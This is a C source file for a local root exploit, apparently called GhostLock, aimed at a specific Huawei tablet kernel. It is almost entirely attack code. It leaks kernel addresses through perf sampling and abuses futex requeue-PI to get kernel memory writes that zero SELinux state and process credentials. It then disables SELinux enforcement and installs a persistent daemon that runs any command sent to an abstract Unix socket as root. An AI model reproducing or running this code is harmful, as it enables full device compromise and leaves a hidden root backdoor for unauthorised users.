/* ghostd.c — GhostLock (CVE-2026-43499) two-write root + daemon
 * Target: Huawei BTK-W09, kernel 5.10.136-gee92b77a949c-dirty
 * Deadlock trigger hardened: poll owner & waiter /proc states, enforce
 * priority split via sched_setattr, print exact errno on FCRQ miss.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <time.h>
#include <sched.h>
#include <pthread.h>
#include <stdarg.h>
#include <sys/syscall.h>
#include <sys/resource.h>
#include <sys/mman.h>
#include <sys/ioctl.h>
#include <sys/select.h>
#include <sys/stat.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <sys/types.h>
#include <sys/fsuid.h>
#include <stddef.h>
#include <signal.h>
#include <linux/perf_event.h>
#include <linux/futex.h>

#ifndef SYS_futex
#define SYS_futex 98
#endif
#ifndef SYS_sched_setattr
#define SYS_sched_setattr 274
#endif

#define GL_KIMAGE_VADDR     0xffffffc010000000ULL
#define OFF_SYS_CALL_TABLE  0x01fd7a78U
#define OFF_INIT_TASK       0x0253b0c0U
#define OFF_SELINUX_STATE   0x027b0838U
#define OFF_CORE_PATTERN    0x02621c70U
#define TASK_PI_WAITERS     0x9a8U

#define PSELECT_NFDS        320
#define SHIFT               4
#define WORDS_PER_SET       (PSELECT_NFDS / 64)

#define FLPI (FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG)
#define FUPI (FUTEX_UNLOCK_PI | FUTEX_PRIVATE_FLAG)
#define FWRQ (FUTEX_WAIT_REQUEUE_PI | FUTEX_PRIVATE_FLAG)
#define FCRQ (FUTEX_CMP_REQUEUE_PI | FUTEX_PRIVATE_FLAG)

static uint64_t g_text=0, g_task=0, g_cred=0;
static uint32_t futex1=0, futex2=0, cycle_futex=0;
static volatile int o_ready=0, w_ready=0, o_blocking=0, w_waiting=0;
static volatile int edeadlk_done=0, pselect_ready=0;
static volatile int walk1_done=0, cred_found=0;
static volatile uint64_t cred_addr=0;
static pid_t w_tid=0, o_tid=0;

static void pr(const char *fmt,...){
    char b[512]; va_list ap; va_start(ap,fmt);
    int n=vsnprintf(b,sizeof(b),fmt,ap); va_end(ap);
    if(n>0) write(STDERR_FILENO,b,n);
}
static long xfutex(uint32_t *u,int op,uint32_t val,void *ts,uint32_t *u2,uint32_t v3){
    return syscall(SYS_futex,u,op,val,ts,u2,v3);
}
static void fdset_put(fd_set *s,int w,uint64_t v){ memcpy((char*)s+w*8,&v,8); }

static int wait_thread_blocked(pid_t tid, int timeout_ms) {
    char path[128], buf[256];
    snprintf(path, sizeof(path), "/proc/self/task/%d/stat", tid);
    int loops = timeout_ms / 5;
    for (int i = 0; i < loops; i++) {
        int fd = open(path, O_RDONLY);
        if (fd >= 0) {
            ssize_t n = read(fd, buf, sizeof(buf) - 1);
            close(fd);
            if (n > 0) {
                buf[n] = 0;
                char *rp = strrchr(buf, ')');
                if (rp && rp[1] == ' ' && (rp[2] == 'S' || rp[2] == 'D')) return 0;
            }
        }
        usleep(5000);
    }
    return -1;
}

static int leak_text(void){
    struct perf_event_attr pe={0};
    pe.type=PERF_TYPE_SOFTWARE; pe.size=sizeof(pe);
    pe.config=PERF_COUNT_SW_CPU_CLOCK; pe.sample_period=800;
    pe.sample_type=PERF_SAMPLE_IP|PERF_SAMPLE_REGS_INTR;
    pe.sample_regs_intr=(1ULL<<33)-1;
    pe.disabled=1; pe.exclude_user=1; pe.exclude_hv=1; pe.exclude_idle=1;
    int fd=(int)syscall(SYS_perf_event_open,&pe,0,-1,-1,0);
    if(fd<0) return -1;
    size_t msz=4096*129;
    void *buf=mmap(NULL,msz,PROT_READ|PROT_WRITE,MAP_SHARED,fd,0);
    if(buf==MAP_FAILED){ close(fd); return -1; }
    ioctl(fd,PERF_EVENT_IOC_ENABLE,0);
    for(volatile int i=0;i<400000;i++) syscall(SYS_getpid);
    ioctl(fd,PERF_EVENT_IOC_DISABLE,0);
    struct perf_event_mmap_page *hdr=buf;
    uint64_t head=hdr->data_head; __sync_synchronize();
    char *bp=(char*)buf+4096; size_t dsz=4096*128; uint64_t pos=hdr->data_tail;
    uint32_t low21=OFF_SYS_CALL_TABLE&0x1FFFFF;
    uint64_t best=0; int bc=0;
    while(pos<head){
        struct perf_event_header *ev=(void*)(bp+(pos%dsz));
        if(!ev->size) break;
        if(ev->type==PERF_RECORD_SAMPLE){
            char *p=(char*)ev+sizeof(*ev); p+=8; uint64_t abi=*(uint64_t*)p; p+=8;
            if(abi==2){ uint64_t *r=(uint64_t*)p;
                for(int i=0;i<33;i++){ uint64_t v=r[i];
                    if(v>GL_KIMAGE_VADDR&&(v&0x1FFFFF)==low21&&((v-OFF_SYS_CALL_TABLE)&0x1FFFFF)==0){
                        if(v==best) bc++; else if(!bc){ best=v; bc=1; } } } } }
        pos+=ev->size;
    }
    munmap(buf,msz); close(fd);
    if(!bc) return -1;
    g_text=best-OFF_SYS_CALL_TABLE;
    return 0;
}

#define MAX_C 4096
typedef struct { uint64_t addr; int count; } cand_t;

static uint64_t dominant_task(void){
    struct perf_event_attr pe={0};
    pe.type=PERF_TYPE_HARDWARE; pe.size=sizeof(pe);
    pe.config=PERF_COUNT_HW_CPU_CYCLES; pe.sample_period=200;
    pe.sample_type=PERF_SAMPLE_REGS_INTR; pe.sample_regs_intr=(1ULL<<31)-1;
    pe.disabled=1; pe.exclude_user=1; pe.exclude_hv=1; pe.exclude_idle=1;
    int fd=(int)syscall(SYS_perf_event_open,&pe,0,-1,-1,0);
    if(fd<0) return 0;
    size_t msz=4096*(1+512);
    void *buf=mmap(NULL,msz,PROT_READ|PROT_WRITE,MAP_SHARED,fd,0);
    if(buf==MAP_FAILED){ close(fd); return 0; }
    ioctl(fd,PERF_EVENT_IOC_ENABLE,0);
    for(volatile int i=0;i<400000;i++) syscall(SYS_getuid);
    ioctl(fd,PERF_EVENT_IOC_DISABLE,0);
    struct perf_event_mmap_page *hdr=buf;
    uint64_t head=hdr->data_head; __sync_synchronize();
    char *bp=(char*)buf+4096; size_t dsz=4096*512; uint64_t pos=hdr->data_tail;
    static cand_t c[MAX_C]; int nc=0,ns=0;
    while(pos<head){
        struct perf_event_header *ev=(void*)(bp+(pos%dsz));
        if(!ev->size||ev->size>4096) break;
        if(ev->type==PERF_RECORD_SAMPLE){
            char *p=(char*)ev+sizeof(*ev); uint64_t abi=*(uint64_t*)p; p+=8;
            if(abi==2){ uint64_t *r=(uint64_t*)p; ns++;
                for(int i=0;i<31;i++){ uint64_t v=r[i];
                    if(v<0xffffff8000000000ULL||v>=0xffffffc000000000ULL||(v&0x3f)) continue;
                    int f=0; for(int k=0;k<nc;k++) if(c[k].addr==v){ c[k].count++; f=1; break; }
                    if(!f&&nc<MAX_C){ c[nc].addr=v; c[nc].count=1; nc++; } } } }
        pos+=ev->size;
    }
    munmap(buf,msz); close(fd);
    int best=-1;
    for(int i=0;i<nc;i++) if(best<0||c[i].count>c[best].count) best=i;
    if(best<0||ns==0) return 0;
    if(c[best].count*100/ns<50) return 0;
    return c[best].addr;
}

static int sample_syscall(int nr, long a0, long a1, long a2, long a3, cand_t *c, int *nc){
    struct perf_event_attr pe={0};
    pe.type=PERF_TYPE_HARDWARE; pe.size=sizeof(pe);
    pe.config=PERF_COUNT_HW_CPU_CYCLES; pe.sample_period=50;
    pe.sample_type=PERF_SAMPLE_REGS_INTR; pe.sample_regs_intr=(1ULL<<31)-1;
    pe.disabled=1; pe.exclude_user=1; pe.exclude_hv=1; pe.exclude_idle=1;
    int fd=(int)syscall(SYS_perf_event_open,&pe,0,-1,-1,0);
    if(fd<0) return -1;
    size_t msz=4096*(1+256);
    void *buf=mmap(NULL,msz,PROT_READ|PROT_WRITE,MAP_SHARED,fd,0);
    if(buf==MAP_FAILED){ close(fd); return -1; }
    ioctl(fd,PERF_EVENT_IOC_ENABLE,0);
    for(volatile int i=0;i<500000;i++) syscall(nr,a0,a1,a2,a3);
    ioctl(fd,PERF_EVENT_IOC_DISABLE,0);
    struct perf_event_mmap_page *hdr=buf;
    uint64_t head=hdr->data_head; __sync_synchronize();
    char *bp=(char*)buf+4096; size_t dsz=4096*256; uint64_t pos=hdr->data_tail;
    *nc=0; int ns=0;
    while(pos<head){
        struct perf_event_header *ev=(void*)(bp+(pos%dsz));
        if(!ev->size||ev->size>4096) break;
        if(ev->type==PERF_RECORD_SAMPLE){
            char *p=(char*)ev+sizeof(*ev); uint64_t abi=*(uint64_t*)p; p+=8;
            if(abi==2){ uint64_t *r=(uint64_t*)p; ns++;
                for(int i=0;i<29;i++){ uint64_t v=r[i];
                    if(v<0xffffff8000000000ULL||v>=0xffffffc000000000ULL) continue;
                    if((v&0xFFF)%192) continue;
                    int f=0; for(int k=0;k<*nc;k++) if(c[k].addr==v){ c[k].count++; f=1; break; }
                    if(!f&&*nc<256){ c[*nc].addr=v; c[*nc].count=1; (*nc)++; } } } }
        pos+=ev->size;
    }
    munmap(buf,msz); close(fd);
    return ns;
}

static uint64_t find_cred_permissive(void){
    cand_t fa[256],cg[256],gg[256],st[256]; int fac=0,cgc=0,ggc=0,stc=0;
    sample_syscall(SYS_faccessat,AT_FDCWD,(long)"/proc/self/exe",R_OK,0,fa,&fac);
    struct { uint32_t v; int p; } ch = { 0x20080522, 0 };
    struct { uint32_t e, p, i; } cd[2] = {{0,0,0},{0,0,0}};
    sample_syscall(SYS_capget,(long)&ch,(long)cd,0,0,cg,&cgc);
    sample_syscall(SYS_getgroups,0,0,0,0,gg,&ggc);
    struct stat stb;
    sample_syscall(SYS_newfstatat,AT_FDCWD,(long)"/proc/self/status",(long)&stb,0,st,&stc);
    pr("[cred] fa=%d cg=%d gg=%d st=%d candidates\n",fac,cgc,ggc,stc);
    uint64_t best=0; int bs=0;
    for(int i=0;i<fac;i++){
        int in_cg=0,in_gg=0,in_st=0,total=fa[i].count;
        for(int j=0;j<cgc;j++) if(cg[j].addr==fa[i].addr){in_cg=1;total+=cg[j].count;break;}
        for(int j=0;j<ggc;j++) if(gg[j].addr==fa[i].addr){in_gg=1;total+=gg[j].count;break;}
        for(int j=0;j<stc;j++) if(st[j].addr==fa[i].addr){in_st=1;total+=st[j].count;break;}
        int cnt=1+in_cg+in_gg+in_st;
        if(fa[i].addr==g_task) continue;
        if(cnt<2) continue;
        pr("[cred] XREF 0x%016llx in %d/4 total=%d\n",(unsigned long long)fa[i].addr,cnt,total);
        if(total>=50 && total<=3000){
            int cur_cnt = best ? (bs >> 20) : 0;
            int cur_total = best ? (bs & 0xFFFFF) : 0;
            if(cnt > cur_cnt || (cnt == cur_cnt && total > cur_total)){
                best=fa[i].addr; bs=(cnt << 20) | total;
            }
        }
    }
    if(!best){ pr("[cred] no moderate-total candidate found\n"); }
    return best;
}

static void build_overlay(fd_set *in, fd_set *out, fd_set *ex,
                          uint64_t target, int prio, uint64_t lock_addr){
    FD_ZERO(in); FD_ZERO(out); FD_ZERO(ex);
    uint64_t tree_pc=(target-8)&~3ULL;
    uint64_t init_task=g_text+OFF_INIT_TASK;
    struct{int gw;uint64_t v;}w[]={
        {SHIFT+0,tree_pc},{SHIFT+1,0},{SHIFT+2,0},
        {SHIFT+3,tree_pc},{SHIFT+4,0},{SHIFT+5,0},
        {SHIFT+6,init_task},{SHIFT+7,lock_addr},
        {SHIFT+8,0},{SHIFT+9,(uint64_t)prio},{SHIFT+10,0},
    };
    for(int i=0;i<11;i++){int gw=w[i].gw,si=gw/WORDS_PER_SET,wi=gw%WORDS_PER_SET;
        fdset_put(si==0?in:si==1?out:ex,wi,w[i].v);}
}

static void start_root_daemon(void){
    pid_t pid=fork();
    if(pid<0) _exit(1);
    if(pid>0) _exit(0);
    setsid();
    pid=fork();
    if(pid<0) _exit(1);
    if(pid>0) _exit(0);

    int devnull=open("/dev/null",O_RDWR);
    if(devnull>=0){ dup2(devnull,0); dup2(devnull,1); dup2(devnull,2); if(devnull>2) close(devnull); }
    signal(SIGPIPE,SIG_IGN);

    int s=socket(AF_UNIX,SOCK_STREAM,0);
    if(s<0) _exit(1);
    struct sockaddr_un addr; memset(&addr,0,sizeof(addr));
    addr.sun_family=AF_UNIX;
    memcpy(addr.sun_path+1,"ghostd",6);
    socklen_t len=offsetof(struct sockaddr_un,sun_path)+1+6;
    if(bind(s,(struct sockaddr*)&addr,len)<0) _exit(1);
    listen(s,8);

    for(;;){
        int c=accept(s,NULL,NULL);
        if(c<0) continue;
        char cmd[4096]; memset(cmd,0,sizeof(cmd));
        ssize_t n=read(c,cmd,sizeof(cmd)-1);
        if(n<=0){ close(c); continue; }
        pid_t p=fork();
        if(p==0){
            dup2(c,0); dup2(c,1); dup2(c,2);
            setuid(0); setgid(0);
            execl("/system/bin/sh","sh","-c",cmd,NULL);
            _exit(127);
        }
        close(c);
        waitpid(p,NULL,0);
    }
}

static void *helper_fn(void *arg){
    (void)arg;
    while(!__atomic_load_n(&cred_found,__ATOMIC_ACQUIRE)) usleep(50000);
    usleep(500000);
    struct {
        uint32_t size; uint32_t sched_policy; uint64_t sched_flags;
        int32_t sched_nice; uint32_t sched_priority;
        uint64_t sched_runtime, sched_deadline, sched_period;
    } attr;
    memset(&attr,0,sizeof(attr));
    attr.size=sizeof(attr);
    attr.sched_policy=3;
    attr.sched_nice=19;
    pr("[H] triggering walk 2 via sched_setattr(waiter=%d)\n",w_tid);
    long r=syscall(SYS_sched_setattr, w_tid, &attr, 0);
    pr("[H] sched_setattr ret=%ld errno=%d\n",r,errno);
    return NULL;
}

static void *owner_fn(void *a){ (void)a; pid_t t=(pid_t)syscall(SYS_gettid); o_tid=t;
    setpriority(PRIO_PROCESS,0,19);
    __atomic_store_n(&futex2,(uint32_t)t,__ATOMIC_RELEASE);
    __atomic_store_n(&o_ready,1,__ATOMIC_RELEASE);
    while(!__atomic_load_n(&w_ready,__ATOMIC_ACQUIRE)) sched_yield();
    __atomic_store_n(&o_blocking,1,__ATOMIC_RELEASE);
    xfutex(&cycle_futex,FLPI,0,NULL,NULL,0);
    xfutex(&cycle_futex,FUPI,0,NULL,NULL,0); return NULL; }

static void *waiter_fn(void *a){ (void)a; pid_t t=(pid_t)syscall(SYS_gettid); w_tid=t;
    while(!__atomic_load_n(&o_ready,__ATOMIC_ACQUIRE)) sched_yield();
    __atomic_store_n(&cycle_futex,(uint32_t)t,__ATOMIC_RELEASE);
    __atomic_store_n(&w_ready,1,__ATOMIC_RELEASE);
    while(!__atomic_load_n(&o_blocking,__ATOMIC_ACQUIRE)) sched_yield();
    usleep(20000);
    __atomic_store_n(&w_waiting,1,__ATOMIC_RELEASE);
    struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts);
    ts.tv_nsec+=500000000; if(ts.tv_nsec>=1000000000){ts.tv_sec++;ts.tv_nsec-=1000000000;}
    xfutex(&futex1,FWRQ,0,&ts,&futex2,0);
    while(!__atomic_load_n(&edeadlk_done,__ATOMIC_ACQUIRE)) sched_yield();

    uint64_t sel_target = g_text + OFF_SELINUX_STATE;
    int bp[2]; pipe(bp);
    int rd=fcntl(bp[0],F_DUPFD,PSELECT_NFDS+64);
    int wr=fcntl(bp[1],F_DUPFD,PSELECT_NFDS+64);
    close(bp[0]); close(bp[1]);

    fd_set in,out,ex;
    build_overlay(&in,&out,&ex, sel_target, 139, g_text+OFF_INIT_TASK+TASK_PI_WAITERS);
    for(int fd=3;fd<PSELECT_NFDS;fd++)
        if(FD_ISSET(fd,&in)||FD_ISSET(fd,&out)||FD_ISSET(fd,&ex)) dup2(rd,fd);
    dup2(rd,PSELECT_NFDS-1); FD_SET(PSELECT_NFDS-1,&ex);
    __atomic_store_n(&pselect_ready,1,__ATOMIC_RELEASE);
    pr("[W] pselect 1: zeroing selinux_state\n");
    struct timespec pts={.tv_sec=5};
    pselect(PSELECT_NFDS,&in,&out,&ex,&pts,NULL);

    {char e[8]={0}; int f=open("/sys/fs/selinux/enforce",O_RDONLY);
     if(f>=0){read(f,e,7);close(f);} pr("[W] enforce=%s",e);}

    xfutex(&cycle_futex,FUPI,0,NULL,NULL,0);
    __atomic_store_n(&walk1_done,1,__ATOMIC_RELEASE);

    pr("[W] finding cred with cross-reference PMU...\n");
    uint64_t cr = find_cred_permissive();
    if(!cr){ pr("[W] cred not found!\n"); close(rd);close(wr); return NULL; }
    pr("[W] cred = 0x%016llx\n",(unsigned long long)cr);
    cred_addr = cr;
    __atomic_store_n(&cred_found,1,__ATOMIC_RELEASE);

    uint64_t cred_target = cr + 0x10;
    build_overlay(&in,&out,&ex, cred_target, 120, g_text+OFF_CORE_PATTERN+8);
    for(int fd=3;fd<PSELECT_NFDS;fd++)
        if(FD_ISSET(fd,&in)||FD_ISSET(fd,&out)||FD_ISSET(fd,&ex)) dup2(rd,fd);
    dup2(rd,PSELECT_NFDS-1); FD_SET(PSELECT_NFDS-1,&ex);
    pr("[W] pselect 2: zeroing cred+0x10\n");
    pts.tv_sec=5;
    pselect(PSELECT_NFDS,&in,&out,&ex,&pts,NULL);

    pr("[W] uid=%d euid=%d\n",getuid(),geteuid());
    if(geteuid()==0 || setresuid(0,0,0)==0){
        setresuid(0,0,0);
        setresgid(0,0,0);
        setfsuid(0);
        setfsgid(0);
        pr("\n*** ROOT uid=%d euid=%d gid=%d ***\n",getuid(),geteuid(),getgid());
        int sf=open("/sys/fs/selinux/enforce",O_WRONLY);
        if(sf>=0){write(sf,"0",1);close(sf);}
        close(rd);close(wr);
        pr("[+] re-exec as root daemon...\n");
        execl("/proc/self/exe","ghostd","--daemon",NULL);
        _exit(1);
    } else {
        pr("[W] setresuid: %s\n",strerror(errno));
        uid_t ru,eu,su; getresuid(&ru,&eu,&su);
        pr("[W] resuid=%d/%d/%d\n",ru,eu,su);
    }
    close(rd);close(wr); return NULL; }

int main(int argc, char **argv){
    if(argc>1 && strcmp(argv[1],"--daemon")==0){
        start_root_daemon();
        return 0;
    }
    pr("=======================================\n");
    pr("  TWO-WRITE ROOT - BTK-W09\n");
    pr("=======================================\n\n");

    if(leak_text()<0){pr("[!] kaslr\n");return 1;}
    pr("[+] _text 0x%016llx\n",(unsigned long long)g_text);
    uint64_t t1=dominant_task(),t2=dominant_task();
    if(!t1||t1!=t2){pr("[!] task unstable\n");return 1;}
    g_task=t1;
    pr("[+] task 0x%016llx\n\n",(unsigned long long)g_task);

    pthread_t o,w,h;
    pthread_create(&o,NULL,owner_fn,NULL);
    pthread_create(&w,NULL,waiter_fn,NULL);
    pthread_create(&h,NULL,helper_fn,NULL);

    /* Wait until waiter signals it's about to block, then confirm waiter and
       owner are actually sleeping in kernel (FUTEX_WAIT_REQUEUE_PI / LOCK_PI). */
    while(!__atomic_load_n(&w_waiting,__ATOMIC_ACQUIRE)) sched_yield();
    if (wait_thread_blocked(w_tid, 1500) < 0) {
        pr("[!] waiter did not block in time\n");
        return 1;
    }
    if (o_tid > 0) wait_thread_blocked(o_tid, 500);

    /* Enforce priority split: waiter nice 15 (prio 135), owner already nice 19 (139). */
    setpriority(PRIO_PROCESS, w_tid, 15);

    /* Trigger rt_mutex_adjust_prio_chain on Huawei kernel via __sched_setscheduler
       (setpriority/set_user_nice does not invoke it on this Huawei kernel). */
    {
        struct {
            uint32_t size; uint32_t sched_policy; uint64_t sched_flags;
            int32_t sched_nice; uint32_t sched_priority;
            uint64_t sched_runtime, sched_deadline, sched_period;
        } attr;
        memset(&attr, 0, sizeof(attr));
        attr.size = sizeof(attr);
        attr.sched_policy = SCHED_BATCH; /* 3 */
        attr.sched_nice = 15;
        long sr = syscall(SYS_sched_setattr, w_tid, &attr, 0);
        pr("[M] sched_setattr(w)=%ld errno=%d\n", sr, errno);
    }
    usleep(30000);

    errno = 0;
    long ret = xfutex(&futex1, FCRQ, 1, (void*)(uintptr_t)1, &futex2, 0);
    pr("[M] FCRQ ret=%ld errno=%d (%s)\n", ret, errno, strerror(errno));
    if(ret!=-1 || errno!=EDEADLK){
        pr("[!] no EDEADLK\n");
        return 1;
    }
    pr("[+] EDEADLK\n");
    __atomic_store_n(&edeadlk_done,1,__ATOMIC_RELEASE);

    while(!__atomic_load_n(&pselect_ready,__ATOMIC_ACQUIRE)) sched_yield();
    usleep(50000); setpriority(PRIO_PROCESS,0,10);
    struct timespec lts; clock_gettime(CLOCK_REALTIME,&lts); lts.tv_sec+=30;
    long ur=xfutex(&cycle_futex,FLPI,0,&lts,NULL,0);
    pr("[M] lock_pi ret=%ld\n",ur);
    if(ur==0) xfutex(&cycle_futex,FUPI,0,NULL,NULL,0);

    pthread_join(h,NULL);
    pthread_join(w,NULL);
    pthread_join(o,NULL);
    return 0;
}
